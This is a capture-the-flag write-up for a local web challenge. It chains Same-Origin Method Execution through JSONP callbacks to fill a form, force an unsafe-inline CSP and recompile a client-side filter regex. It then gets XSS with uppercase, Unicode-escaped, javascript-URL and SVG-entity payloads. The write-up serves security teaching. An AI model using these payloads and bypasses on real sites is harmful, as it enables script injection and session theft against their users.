# something

The idea of this challenge is a long chain of [Same-Origin Method Execution](https://www.someattack.com/) (SOME).

Arbitrary content can be rendered on `/render/:id`, but with the non-admin session the CSP may only be `script-src 'none'` or `script-src 'self'`. On the same origin, there is a `/jsonp/:id` endpoint that's commonly abused in CSP bypasses, and allowed by `'self'`.

Callbacks may only match `/^[\w.]+$/` (`A-Za-z0-9_.`), so no arbitrary JavaScript, only variable names and property access. Callbacks are *called* so a method like `.click()` on an interactive element can trigger its click handler. This is the basic idea of the SOME attack. You can access arbitrary elements through a combination of `.firstElementChild` (go 1 deeper) and `.nextElementSibling` (go 1 after).

On the `/render/:id` where the payload executes, there is not much to click. But through `opener` it can click elements on other same-origin pages too, like the form on `/`. The submit button can be reached like this (with any valid UUID like `bdbf949b-122a-4cd0-8c7e-7bf584171f7c`):

```html
<script src="/jsonp/bdbf949b-122a-4cd0-8c7e-7bf584171f7c?callback=opener.document.body.firstChild.nextElementSibling.firstElementChild.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.click"></script>
```

Trying to create this interactively gets blocked by client-side validation noticing the `script` tag:

```js
var HTML_UNSAFE_RE = /script|iframe|action|href|attributeName|on[a-z]+/i;

function checkHtml() {
  if (HTML_UNSAFE_RE.test(form.html.value)) {
    form.html.setCustomValidity("HTML contains blocked content");
  }
  ...
}
```

There is no server-side validation, so you can simply edit the payload in a proxy like Burp Suite, with Python, or even in the browser by creating an Override that disables the function.

```py
import requests

HOST = "http://localhost:3000"

r = requests.post(HOST, json={
    "title": "test",
    "csp": "self",
    "date": "2026-01-01",
    "html": '<script src="/jsonp/bdbf949b-122a-4cd0-8c7e-7bf584171f7c?callback=opener.document.body.firstChild.nextElementSibling.firstElementChild.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.nextElementSibling.click"></script>',
})
print(r.json()["url"])  # /render/eb69eeaa-fb77-4a54-97fa-01bb24a79438
```

Then, to fill the `opener` reference with `/` we can create a simple attack page like this on our own domain:

```html
<script>
  const HOST = "http://localhost:3000";

  const blob = new Blob([`
    <script>
      setTimeout(() => {
        location.href = "${HOST}/render/eb69eeaa-fb77-4a54-97fa-01bb24a79438";
      }, 1000);
    <\/script>
  `], { type: "text/html" });
  w = window.open(URL.createObjectURL(blob), "", "popup");
  location.href = HOST;
</script>
```

Visiting it (with popup blocker disabled, as it will be in the headless bot), we see in the main window (`/`) that an error under the Title field:

> Please fill out this field.

We successfully clicked submit, but the required fields are not all filled in. Looking at the JavaScript logic, we can see a small bit of code that at least fills in the HTML textarea:

```js
var html = new URLSearchParams(location.search).get("html");
if (html) {
  form.html.value = html;
}
```

But that still leaves the required title empty. Luckily, we can execute multiple methods with the SOME attack. So if we first execute some method to fill the title, then submit, we can get somewhere. Normally, you'd fill an input field with the `.value=` setter, but we can only call methods and not even with control over the arguments. The call looks like this (`?callback=console.log`):

```js
/**/ typeof console.log === 'function' && console.log({"title":"test","csp":"script-src 'self'","date":"2026-01-01","html":"...","id":"02447123-117d-4b99-818b-1c99c4d89e7d"});
```

After a bit of googling, can take inspiration from ["the cult of 8 bit"](https://ctftime.org/writeup/36068), where they found the [`setRangeText(replacement)`](https://developer.mozilla.org/en-US/docs/Web/API/HTMLInputElement/setRangeText) method which supports a single argument. An object gets stringified to `[object Object]` and becomes the new input value!

```js
opener.document.body.firstChild.nextElementSibling.title.setRangeText({})
```

Now the required title has a value, but submit still complains about the Publish At field which is required and not filled out. This `<input type="date">` does not support `setRangeText` so we need another method to set it to some value. We can get all its properties and log the functions:

```js
function props(obj) {
  // Source: https://stackoverflow.com/a/30158566/10508498
  var p = [];
  for (; obj != null; obj = Object.getPrototypeOf(obj)) {
    var op = Object.getOwnPropertyNames(obj);
    for (var i = 0; i < op.length; i++) {
      if (p.indexOf(op[i]) == -1) {
        p.push(op[i]);
      }
    }
  }
  return p;
}

const date = document.querySelector('input[type=date]');
for (const p of props(date)) {
  if (typeof date[p] === 'function') console.log(date[p])
}
```

There we quickly find the methods [`stepUp()`](https://developer.mozilla.org/en-US/docs/Web/API/HTMLInputElement/stepUp) and [`stepDown()`](https://developer.mozilla.org/en-US/docs/Web/API/HTMLInputElement/stepDown). Calling that with `{}` as the first argument, it gets coerced to the number 0 and takes the current (default) value 01/01/1970 and adds nothing, then sets that value ("01/01/1970"). The result is that the Publish At field is set to *something*, and its `required` is fulfilled.

```js
opener.document.body.firstChild.nextElementSibling.date.stepUp({})
```

The HTML textarea can already be filled with `?html=anything`. Clicking submit now successfully creates the page rendering `anything`. But the CSP is still `script-src 'none'` because we didn't change the `<select>` in the form. The admin that this will execute on will have access to the `script-src 'unsafe-inline'` option which is our clear path to victory.

```html
<select name="csp">
    <option value="none">script-src 'none'</option>
    <option value="self">script-src 'self'</option>
    <option value="unsafe" <%= isAdmin ? "" : "disabled" %>>script-src 'unsafe-inline'</option>
</select>
```

We just have to select that 3rd option using more SOME. We can make use of the fact that a `<select>` always has a value, by default its first `<option>` being `script-src 'none'`. But if we simply *delete* the `none` and `self` options, `unsafe-inline` will remain as the first and only option, becoming automatically selected. There is a simple [`.remove()`](https://developer.mozilla.org/en-US/docs/Web/API/Element/remove) method we can call on both options.

```js
opener.document.body.firstChild.nextElementSibling.csp.firstElementChild.remove({})
opener.document.body.firstChild.nextElementSibling.csp.firstElementChild.remove({})
```

This leaves `script-src 'unsafe-inline'` as the CSP value, and when we submit this form the `anything` HTML is rendered under this effectively non-existent Content Security Policy. You'd think just change the HTML to `<script>alert(origin)</script>` now, but unfortunately we hit another last check:

> HTML contains blocked content

We hit the client-side `HTML_UNSAFE_RE` regex again... With its value `/script|iframe|action|href|attributeName|on[a-z]+/i`. We can take a brief look at the [PortSwigger XSS cheat sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet) but quickly realize that this blocks all known payloads. Even things that require clicks would work because using SOME again we can click any element afterward. But all roads still seem blocked.

Instead of working through this regex, we can try to think of ways we can *disable* the regex. We can access it using our SOME attack through `opener.HTML_UNSAFE_RE` but similar to input values, not necessarily set it. However, there is one obscure method that saves us: [`.compile()`](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/RegExp/compile). Calling it with an object as its first argument stringifies it to `[object Object]` and replaces the regex in-place!

```js
opener.HTML_UNSAFE_RE.compile({})
console.log(opener.HTML_UNSAFE_RE)  // /[object Object]/
```

The submission logic now uses *that* regex for validating the HTML. It may not match. Its syntax with `[...]` defines a character set made up of ` Obcejot`. So these characters are now effectively blocked, others are now allowed. Still, a lot of XSS payloads don't make it through, like `script` contains `t` and `iframe` contains `e`. The nice thing though is that this recompilation also *resets the flags*, so the regex is no longer case sensitive. Of the capital letters, only `O` is blocked. This allows `<SCRIPT>` to bypass it and run any JavaScript code!

```html
<SCRIPT>ANYTHING</SCRIPT>
```

We can successfully submit this, and it will run under the unsafe CSP:

> Uncaught ReferenceError: ANYTHING is not defined

Though now we hit one last hurdle, `ANYTHING` works but `anything` doesn't, due to `t` being blocked. Common payloads like `eval` also contain `e`, which we can't bypass with capitalization again because JavaScript is case-sensitive unlike HTML. The classic [JSFuck](https://jsfuck.com/) encoding that doesn't use alphanumeric characters also doesn't work, because while it's allowed by the regex, it internally constructs `[].at.constructor("...")` which triggers the CSP `unsafe-eval` directive, as evaluating code from strings is still not allowed.

Luckily, we can bypass the filter easily with an obscure JavaScript feature, being that *names may be Unicode-escaped* and still resolve, like:

```js
al\u0065r\u0074(\u006frigin)
```

It still executes `alert(origin)`! 

> PS. I later found some easier ways to achieve arbitrary JS in this filter, using `javascript:` URL encoding:
>
> ```html
> <IFRAME/SRC="JAVASCRIPT:al%65r%74(%6frigin)"></IFRAME>
> ```
>
> Or with `<SVG><SCRIPT>`, allowing the use of HTML entities *inside* your JavaScript code to avoid forbidden characters:
>
> ```html
> <SVG><SCRIPT>al&#101;r&#116;(&#111;rigin)</SCRIPT></SVG>
> ```

Now we have a full chain. Using SOME to fill out the form fields, replace the regex, and bypass the new regex with some HTML that doesn't match it to get XSS in an unsafe CSP. The full payload to `console.log(document.cookie)` can be found in [`s.py`](solve/s.py).
